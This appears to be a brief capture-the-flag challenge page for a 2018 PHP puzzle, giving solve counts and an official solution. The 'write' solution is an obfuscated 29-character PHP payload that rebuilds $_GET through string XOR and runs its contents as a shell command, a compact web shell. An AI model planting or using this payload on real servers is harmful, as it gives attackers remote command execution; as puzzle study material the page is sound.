### Summary
PHP Phuck read and write

### Info
[Source code](../tree/master/2018/PatchPeepHuck)

* Solved for r: 3 / 17 
* Solved for w: 2 / 17

### Official Solution
* r: Change `@` to `!` and then run (*Why?*)
* w: ```<?=`{${'!:;/'^'~}~{'}['`']}`;``` (29 characters) => ```<?=`$_GET['`']`;```
  * Let me know if you have a shorter one or more interesting one

### Write-ups
`<?='';`